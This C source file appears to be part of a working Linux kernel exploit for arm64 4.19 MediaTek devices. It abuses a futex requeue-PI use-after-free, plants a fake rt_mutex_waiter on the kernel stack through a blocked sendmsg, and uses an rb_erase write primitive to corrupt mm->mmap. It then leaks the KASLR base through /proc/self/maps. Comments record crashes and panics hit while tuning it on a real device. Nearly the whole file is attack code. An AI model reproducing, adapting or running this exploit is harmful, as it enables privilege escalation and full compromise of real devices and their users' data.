#include "common.h"

#define SLIDE_MAX_ATTEMPTS 3
#define SLIDE_CONSUME_DELAY 2000
#define SLIDE_PSELECT_NFDS PSELECT_ROUTE_NFDS
#define SLIDE_WAIT_SECONDS 2

static uint32_t slide_f_wait;
static uint32_t slide_f_pi_target;
static uint32_t slide_f_pi_chain;
static atomic_int slide_waiter_ready;
static atomic_int slide_waiter_waiting;
static atomic_int slide_owner_started;
static atomic_int slide_route_done;
static atomic_int slide_waiter_tid;
static atomic_int slide_owner_tid;
static atomic_int slide_consume_calls;
static atomic_int slide_consume_go;
static atomic_int slide_consume_seen;
static atomic_int slide_consume_lost;
static atomic_int slide_consume_enter_sched;
static atomic_int slide_consume_stop;
static atomic_int slide_consume_sched_ok;
static atomic_int slide_consume_last_sched_ret;
static atomic_int slide_consume_last_sched_errno;
static uintptr_t slide_write_target;
static uintptr_t slide_write_value;

int slide_pselect_words_per_set(void) {
  int bits_per_word = (int)(8 * sizeof(unsigned long));
  return (SLIDE_PSELECT_NFDS + bits_per_word - 1) / bits_per_word;
}

int slide_pselect_put_global_word(
    fd_set *in, fd_set *out, fd_set *ex, int words_per_set,
    int global_word, uint64_t value) {
  if (global_word < 0) {
    return 0;
  }

  int set_idx = global_word / words_per_set;
  int word_idx = global_word % words_per_set;
  switch (set_idx) {
    case 0:
      fdset_put_word(in, word_idx, value);
      return 1;
    case 1:
      fdset_put_word(out, word_idx, value);
      return 1;
    case 2:
      fdset_put_word(ex, word_idx, value);
      return 1;
    default:
      return 0;
  }
}

void slide_pselect_put_waiter_word(
    fd_set *in, fd_set *out, fd_set *ex, int words_per_set,
    int waiter_word, int shift, uint64_t value, const char *name) {
  int global_word = shift + waiter_word;
  int placed = slide_pselect_put_global_word(
      in, out, ex, words_per_set, global_word, value);
  if (!placed) {
    pr_warning("slide pselect cannot place %s waiter_word=%d global_word=%d "
               "words_per_set=%d nfds=%d\n",
               name, waiter_word, global_word, words_per_set,
               SLIDE_PSELECT_NFDS);
  }
}

void prepare_slide_pselect_fdsets(fd_set *in, fd_set *out, fd_set *ex) {
  FD_ZERO(in);
  FD_ZERO(out);
  FD_ZERO(ex);

  int words_per_set = slide_pselect_words_per_set();
  int shift = PSELECT_WAITER_WORD_SHIFT;
  struct slide_waiter_word {
    int word;
    int shift;
    uint64_t value;
    const char *name;
  } words[] = {
    {0, shift, SLIDE_LOGGERS_0_1, "tree_pc"},
    {1, shift, 0, "tree_right"},
    {2, shift, SLIDE_RANDOM_BOOT_ID_DATA, "tree_left"},
    {3, shift, FAKE_WAITER_PRIO, "tree_prio"},
    {4, shift, 0, "tree_deadline"},
    {5, shift, SLIDE_LOGGERS_0_1, "pi_parent"},
    {6, shift, 0, "pi_right"},
    {7, shift, SLIDE_RANDOM_BOOT_ID_DATA, "pi_left"},
    {8, shift, FAKE_WAITER_PRIO, "pi_prio"},
    {9, shift, 0, "pi_deadline"},
    {10, shift, SLIDE_INIT_TASK, "task"},
    {11, shift, fake_lock, "lock"},
    {12, shift, 3, "wake_state"},
  };
  for (size_t i = 0; i < sizeof(words) / sizeof(words[0]); i++) {
    struct slide_waiter_word *w = &words[i];
    slide_pselect_put_waiter_word(
        in, out, ex, words_per_set, w->word, w->shift, w->value, w->name);
  }
}

void open_slide_selected_fds(fd_set *in, fd_set *out, fd_set *ex, int read_fd) {
  for (int fd = 0; fd < SLIDE_PSELECT_NFDS; fd++) {
    if (FD_ISSET(fd, in) || FD_ISSET(fd, out) || FD_ISSET(fd, ex)) {
      dup2(read_fd, fd);
    }
  }
  dup2(read_fd, SLIDE_PSELECT_NFDS - 1);
  FD_SET(SLIDE_PSELECT_NFDS - 1, ex);
}

/* ---- 4.19 stack-waiter injection (sendmsg carrier) ---------------------
 * The stale rt_mutex_waiter sits at stack_top - STACK_TOP_TO_RT_WAITER
 * (0x338) inside do_futex (futex_wait_requeue_pi is inlined there).
 * ___sys_sendmsg's on-stack `struct sockaddr_storage address` is at the
 * same offset:  0x140 (pt_regs) + 0x20 (el0_svc_handler) + 0x40
 * (el0_svc_common) + 0x20 (__arm64_sys_sendmsg) + 0xa0 (__sys_sendmsg)
 * + 0x190 (___sys_sendmsg) - 0xb8 (address offset in its frame) = 0x338.
 * copy_msghdr_from_user -> move_addr_to_kernel copies msg_name straight
 * into that buffer, so sendmsg(msg_name = fake waiter) overwrites the
 * freed waiter slot byte for byte.  pselect cannot do this on 4.19.
 *
 * 4.19 (MTK) struct rt_mutex_waiter layout (0x50 bytes, from DWARF):
 *   0x00 rb_node tree_entry   (__rb_parent_color, rb_right, rb_left)
 *   0x18 rb_node pi_tree_entry
 *   0x30 task, 0x38 lock, 0x40 prio(int), 0x48 deadline
 */
static void slide_fill_waiter419(unsigned char *b) {
  memset(b, 0, 128);
  /* rb_erase write primitive (rt_mutex_dequeue in chain walk [7]):
   *   tmp = node->rb_left = tree_left  -> target address
   *   pc  = node->__rb_parent_color    -> value written to *(target)
   * Slide stage: write fake_vma pointer into mm->mmap (both runtime addresses,
   * no KASLR needed).  Then /proc/self/maps walks the fake vma and its fake
   * dentry prints the 8 bytes at &mm->binfmt (elf_format, image pointer). */
  put64(b, 0x00, slide_write_value);   /* tree.__rb_parent_color = value */
  put64(b, 0x08, 0);                   /* tree.rb_right */
  put64(b, 0x10, slide_write_target);  /* tree.rb_left = target (&mm->mmap) */
  put64(b, 0x18, 0);                   /* pi fields unused (owner == 0) */
  put64(b, 0x20, 0);
  put64(b, 0x28, 0);
  put64(b, 0x30, fake_task);           /* task (wake_up_process target) */
  put64(b, 0x38, fake_lock);           /* lock */
  put32(b, 0x40, FAKE_WAITER_PRIO);    /* prio (int) */
  put64(b, 0x48, 0);                   /* deadline */
}

void slide_pselect_stack_copy(void) {
  if (!page_base || !fake_lock || !fake_w0) {
    pr_error("slide sendmsg missing kernel page base=%016zx lock=%016zx w0=%016zx\n",
             page_base, fake_lock, fake_w0);
    return;
  }

  unsigned char waiter[128];
  slide_fill_waiter419(waiter);

  int fd = make_blocked_tcp_carrier();
  if (fd < 0) {
    pr_error("slide carrier setup failed\n");
    return;
  }

  atomic_store(&slide_consume_stop, 0);
  atomic_store(&slide_consume_go, 0);
  atomic_store(&slide_consume_seen, 0);
  atomic_store(&slide_consume_lost, 0);
  atomic_store(&slide_consume_enter_sched, 0);
  atomic_store(&slide_consume_calls, 0);
  atomic_store(&slide_consume_sched_ok, 0);
  atomic_store(&slide_consume_last_sched_ret, -1);
  atomic_store(&slide_consume_last_sched_errno, 0);

  pr_info("slide sendmsg stack copy tgt=%016zx val=%016zx page=%016zx lock=%016zx\n",
          slide_write_target, slide_write_value, page_base, fake_lock);

  atomic_store(&slide_consume_go, 1);
  errno = 0;
  /* Blocks in tcp_sendmsg (full loopback sndbuf): the fake waiter stays
   * live on this thread's kernel stack (stack_top-0x338) while asleep. */
  ssize_t sr = carrier_sendmsg_block(fd, waiter, 0x50);
  int se = errno;

  pr_info("slide sendmsg returned %zd errno=%d calls=%d sched_ok=%d\n",
          sr, se, atomic_load(&slide_consume_calls),
          atomic_load(&slide_consume_sched_ok));
  close(fd);
  atomic_store(&slide_consume_stop, 1);
  atomic_store(&slide_consume_go, 0);
  atomic_store(&slide_route_done, 1);
}

void *slide_consumer_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();
  pin_to_core(CONSUMER_CORE);

  int seen = 0;
  for (;;) {
    int seq = atomic_load(&slide_consume_go);
    if (seq == 0 || seq == seen) {
      __asm__ volatile("yield" ::: "memory");
      if (atomic_load(&slide_consume_stop)) {
        return NULL;
      }
      continue;
    }

    seen = seq;
    atomic_store(&slide_consume_seen, seen);
    for (unsigned long spin = 0; spin < SLIDE_CONSUME_DELAY; spin++) {
      __asm__ volatile("yield" ::: "memory");
    }
    if (atomic_load(&slide_consume_go) != seq) {
      int lost = atomic_load(&slide_consume_lost) + 1;
      atomic_store(&slide_consume_lost, lost);
      continue;
    }

    int tid = atomic_load(&slide_waiter_tid);
    if (!wait_thread_sendmsg_blocked(tid, 2000)) {
      pr_warning("slide consumer waiter tid=%d not blocked in sendmsg\n", tid);
      atomic_store(&slide_consume_stop, 1);
      atomic_store(&slide_consume_go, 0);
      atomic_store(&slide_route_done, 1);
      return NULL;
    }
    usleep(2000);
    int calls = atomic_load(&slide_consume_calls);
    int entered = atomic_load(&slide_consume_enter_sched) + 1;
    atomic_store(&slide_consume_enter_sched, entered);
    atomic_store(&slide_consume_calls, calls + 1);
    pr_info("slide consumer before tgkill tid=%d calls=%d\n", tid, calls);
    errno = 0;
    long alive_ret = syscall(SYS_tgkill, getpid(), tid, 0);
    int alive_errno = errno;
    pr_info("slide consumer before sched tid=%d alive_ret=%ld "
            "alive_errno=%d\n",
            tid, alive_ret, alive_errno);
    errno = 0;
    long ret = sched_setattr_tid(tid, (calls % 19) + 1);
    int saved_errno = errno;
    pr_info("slide consumer sched tid=%d alive_ret=%ld alive_errno=%d "
            "sched_ret=%ld sched_errno=%d\n",
            tid, alive_ret, alive_errno, ret, saved_errno);
    atomic_store(&slide_consume_last_sched_ret, (int)ret);
    atomic_store(&slide_consume_last_sched_errno, saved_errno);
    if (ret == 0) {
      int sched_ok = atomic_load(&slide_consume_sched_ok) + 1;
      atomic_store(&slide_consume_sched_ok, sched_ok);
    }
    atomic_store(&slide_route_done, 1);
    atomic_store(&slide_consume_stop, 1);
    atomic_store(&slide_consume_go, 0);
    return NULL;
  }
}

void *slide_waiter_thread(void *arg __attribute__((unused))) {
  int tid = (int)SYSCHK(syscall(SYS_gettid));
  atomic_store(&slide_waiter_tid, tid);

  if (futex_op(&slide_f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0) != 0) {
    pr_error("slide waiter lock chain errno=%d\n", errno);
    return NULL;
  }

  atomic_store(&slide_waiter_ready, 1);
  while (!atomic_load(&slide_owner_started)) {
    usleep(1000);
  }

  struct timespec timeout;
  SYSCHK(clock_gettime(CLOCK_MONOTONIC, &timeout));
  timeout.tv_sec += SLIDE_WAIT_SECONDS;

  atomic_store(&slide_waiter_waiting, 1);
  futex_op(&slide_f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &timeout,
           &slide_f_pi_target, 0);
  futex_op(&slide_f_pi_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);

  slide_pselect_stack_copy();
  atomic_store(&slide_route_done, 1);

  for (;;) {
    sleep(1);
  }
}

void *slide_owner_thread(void *arg __attribute__((unused))) {
  atomic_store(&slide_owner_tid, (int)SYSCHK(syscall(SYS_gettid)));
  if (futex_op(&slide_f_pi_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0) != 0) {
    pr_error("slide owner lock target errno=%d\n", errno);
    return NULL;
  }

  while (!atomic_load(&slide_waiter_ready)) {
    usleep(1000);
  }

  atomic_store(&slide_owner_started, 1);
  futex_op(&slide_f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);

  for (;;) {
    sleep(1);
  }
}

int hex_value(char c) {
  if (c >= '0' && c <= '9') {
    return c - '0';
  }
  if (c >= 'a' && c <= 'f') {
    return c - 'a' + 10;
  }
  if (c >= 'A' && c <= 'F') {
    return c - 'A' + 10;
  }
  return -1;
}

uint64_t slide_read_stext(void) {
  char buf[4096];
  int fd = open("/proc/self/maps", O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    pr_warning("slide maps open failed errno=%d\n", errno);
    return 0;
  }
  ssize_t n = read(fd, buf, sizeof(buf) - 1);
  int saved_errno = errno;
  close(fd);
  if (n <= 0) {
    pr_warning("slide maps read failed n=%zd errno=%d\n", n, saved_errno);
    return 0;
  }
  buf[n] = 0;
  pr_info("slide maps dump: %.240s\n", buf);

  char *nl = memchr(buf, '\n', (size_t)n);
  if (!nl) {
    nl = buf + n;
  }
  size_t linelen = (size_t)(nl - buf);
  if (linelen == 0 || linelen >= sizeof(buf)) {
    pr_warning("slide maps line bad len=%zu\n", linelen);
    return 0;
  }
  char line[512];
  size_t copy = linelen < sizeof(line) - 1 ? linelen : sizeof(line) - 1;
  memcpy(line, buf, copy);
  line[copy] = 0;

  unsigned long long start = 0, end = 0, pgoff = 0, ino = 0;
  char perms[8] = {0};
  char dev[16] = {0};
  int got = sscanf(line, "%llx-%llx %7s %llx %15s %llu",
                   &start, &end, perms, &pgoff, dev, &ino);
  if (got != 6) {
    pr_warning("slide maps parse failed got=%d line=%.120s\n", got, line);
    return 0;
  }
  uint64_t leaked = (uint64_t)ino;
  pr_info("slide maps ino_leak start=%llx end=%llx perms=%s dev=%s "
          "ino=%016llx\n",
          start, end, perms, dev, ino);

  static const uint64_t syms[2] = {
      SLIDE_ARCH_GET_UNMAPPED_AREA_IMAGE,
      SLIDE_ARCH_GET_UNMAPPED_AREA_TOPDOWN_IMAGE,
  };
  /* arm64 4.19 KASLR (arch/arm64/kernel/kaslr.c, kaslr_early_init):
   *   offset = BIT(VA_BITS-3) + (seed & ((1<<(VA_BITS-2))-1) & ~(2M-1))
   * with VA_BITS=39 -> slide in [0x1000000000, 0x3000000000), 2MB aligned. */
  for (int i = 0; i < 2; i++) {
    if (leaked <= syms[i]) {
      continue;
    }
    uint64_t slide = leaked - syms[i];
    if ((slide & 0x200000ULL - 1) != 0) {
      continue;
    }
    if (slide < 0x1000000000ULL || slide >= 0x3000000000ULL) {
      continue;
    }
    uint64_t stext = KIMAGE_TEXT_BASE + slide;
    pr_success("slide maps_leaked_get_unmapped_area pid=%d ino=%016llx "
               "sym=%016llx idx=%d slide=%016llx stext=%016llx\n",
               getpid(), (unsigned long long)leaked,
               (unsigned long long)syms[i], i,
               (unsigned long long)slide, (unsigned long long)stext);
    return stext;
  }
  pr_warning("slide maps leaked value not a valid KASLR slide: ino=%016llx\n",
             (unsigned long long)leaked);
  return 0;
}
uint64_t slide_child_leak_stext(void) {
  slide_write_target = slide_own_mm + MM_MMAP_OFF;
  slide_write_value = page_base + SKB_DATA_DELTA + LEAK_VMA_OFF;
  pr_info("slide write mm=%016zx tgt=%016zx val=%016zx\n",
          slide_own_mm, slide_write_target, slide_write_value);
  pthread_t waiter;
  pthread_t owner;
  pthread_t consumer;
  SYSCHK(pthread_create(&waiter, NULL, slide_waiter_thread, NULL));
  SYSCHK(pthread_create(&owner, NULL, slide_owner_thread, NULL));
  SYSCHK(pthread_create(&consumer, NULL, slide_consumer_thread, NULL));

  while (!atomic_load(&slide_waiter_waiting) ||
         !atomic_load(&slide_owner_started)) {
    usleep(1000);
  }

  /* racy trigger if called before W is queued on f_wait / O is blocked on
   * f_pi_chain: requeue then succeeds without the EDEADLK rollback, no stale
   * pi_blocked_on is left and the sched_setattr chain is a no-op.
   * Wait until both threads are actually sleeping in the futex syscalls. */
  int wtid = atomic_load(&slide_waiter_tid);
  int otid = atomic_load(&slide_owner_tid);
  int ws = wait_thread_sleeping(wtid, 1000);
  int os = wait_thread_sleeping(otid, 1000);
  pr_info("slide requeue wait ws=%d os=%d wtid=%d otid=%d\n", ws, os, wtid,
          otid);
  usleep(1000);

  errno = 0;
  long qret = futex_op(&slide_f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void *)1,
                       &slide_f_pi_target, 0);
  int qerrno = errno;
  pr_info("slide requeue ret=%ld errno=%d\n", qret, qerrno);

  /* 30s, not 10s: on this device the sched_setattr chain walk has been
   * observed to take ~10-13s under load (consumer's "sched" print shows up
   * only during the next attempt otherwise).  A shorter timeout makes the
   * parent abandon a route that is still about to complete, which starts a
   * cascade of poisoned slide children. */
  for (int i = 0; i < 300 && !atomic_load(&slide_route_done); i++) {
    usleep(100000);
  }
  if (!atomic_load(&slide_route_done)) {
    pr_warning("slide route timeout\n");
    return 0;
  }

  return slide_read_stext();
}

int slide_leak_kernel_base(void) {
  for (int attempt = 1; attempt <= SLIDE_MAX_ATTEMPTS; attempt++) {
    int fds[2];
    SYSCHK(pipe(fds));
    pid_t worker = SYSCHK(fork());
    if (worker == 0) {
      SYSCHK(close(fds[0]));
      disable_rseq_for_thread();
      log_slide_child_context();
      uint64_t stext = 0;
      /* First leak *our own* mm_struct (KernelSnitch collisions measured on
       * this thread's mm).  prepare_kernel_page's own leak runs inside
       * clone_leak_child, so its candidate is the dead child's mm -- good
       * for the freed payload page, useless as a write target. */
      slide_own_mm = slide_leak_own_mm();
      pr_info("slide own mm=%016zx\n", slide_own_mm);
      if (slide_own_mm) {
        page_base = prepare_good_kernel_page(PAGE_PAYLOAD_SLIDE);
        if (page_base && fake_lock && fake_task && leaked_mm_struct) {
          pr_info("slide worker page=%016zx dead_mm=%016zx own_mm=%016zx\n",
                  page_base, leaked_mm_struct, slide_own_mm);
          stext = slide_child_leak_stext();
        }
      }
      (void)!write(fds[1], &stext, sizeof(stext));
      SYSCHK(close(fds[1]));
      /* Exit only when it is provably safe:
       *  - no sched_setattr was ever fired (calls == 0), or
       *  - the fired sched_setattr already returned (last_sched_ret != -1).
       * If a chain walk is still in flight (calls > 0, last_sched_ret == -1)
       * it may be spinning in rt_mutex_adjust_prio_chain on a stale
       * task->pi_blocked_on.  exit_group() would kill the waiter thread and
       * free its kernel stack, and the spinner would then fault on the freed
       * stack (seen: RCU stall at chain+0x118 then Oops at chain+0x84 reading
       * waiter->lock from an unmapped stack page).  Keep the whole thread
       * group (and the waiter's stack) alive instead. */
      int sched_calls = atomic_load(&slide_consume_calls);
      int sched_ret = atomic_load(&slide_consume_last_sched_ret);
      if (!stext) {
        /* NEVER exit with this mm: the slide write makes mm->mmap point at
         * the fake vma in the payload page; exit_mmap() would then walk it
         * (bad pgd -> panic, seen as pid 15001 "true" in unmap_page_range).
         * Keep the whole thread group (and the waiter stacks) alive. */
        pr_warning("slide worker keeps route threads alive stext=%016llx "
                   "calls=%d last_sched_ret=%d\n",
                   (unsigned long long)stext, sched_calls, sched_ret);
      }
      for (;;) {
        pause();
      }
    }
    SYSCHK(close(fds[1]));
    uint64_t stext = 0;
    ssize_t n = read(fds[0], &stext, sizeof(stext));
    SYSCHK(close(fds[0]));
    if (n != (ssize_t)sizeof(stext) || !stext) {
      pr_warning("slide attempt %d failed n=%zd\n", attempt, n);
      continue;
    }
    /* arm64 4.19 KASLR slide (arch/arm64/kernel/kaslr.c, VA_BITS=39):
     *   slide = BIT(36) + (seed & ((1<<37)-1) & ~(2M-1))
     *         -> [0x1000000000, 0x3000000000), 2MB aligned.  Anything else
     * means the leak was corrupt -> abort rather than write to a bogus
     * address (that caused the last panic). */
    uint64_t slide_chk = stext - KIMAGE_TEXT_BASE;
    if ((slide_chk & 0x1fffffULL) != 0 ||
        slide_chk < 0x1000000000ULL || slide_chk >= 0x3000000000ULL) {
      pr_error("slide attempt %d bad stext=%016llx slide=%016llx\n",
               attempt, (unsigned long long)stext,
               (unsigned long long)slide_chk);
      continue;
    }
    kaslr_base = stext;
    kaslr_slide = kaslr_base - KIMAGE_TEXT_BASE;
    pr_success("slide-kaslr-ok pid=%d base=%016llx slide=%016llx\n",
               getpid(), (unsigned long long)kaslr_base,
               (unsigned long long)kaslr_slide);
    return 1;
  }

  return 0;
}
